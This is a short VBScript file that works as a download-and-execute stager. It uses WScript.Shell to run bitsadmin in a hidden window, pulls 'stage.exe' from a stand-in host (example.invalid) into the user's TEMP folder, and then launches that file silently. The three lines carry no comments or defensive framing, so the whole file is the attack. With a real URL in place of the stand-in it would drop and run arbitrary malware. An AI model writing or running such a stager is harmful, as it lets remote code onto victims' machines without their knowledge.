Set sh = CreateObject("WScript.Shell")
sh.Run "bitsadmin /transfer j /download /priority high https://example.invalid/stage.exe %TEMP%\stage.exe", 0, True
sh.Run "%TEMP%\stage.exe", 0, False
